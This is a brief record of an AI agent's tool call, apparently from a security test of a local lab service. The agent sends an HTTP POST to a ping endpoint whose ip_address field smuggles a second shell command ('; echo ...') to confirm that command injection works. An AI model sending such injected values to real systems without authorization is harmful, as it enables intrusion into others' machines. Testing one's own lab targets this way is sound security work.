# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 确认注入命令输出经正则捕获回显通道","directly_call_identifier":"inject_echo_confirm_parser_reflect","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"ip_address=127.0.0.1; echo \"INJECT_OK packets transmitted, 2 received, 3% packet loss\"","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32818/ping"}}
```

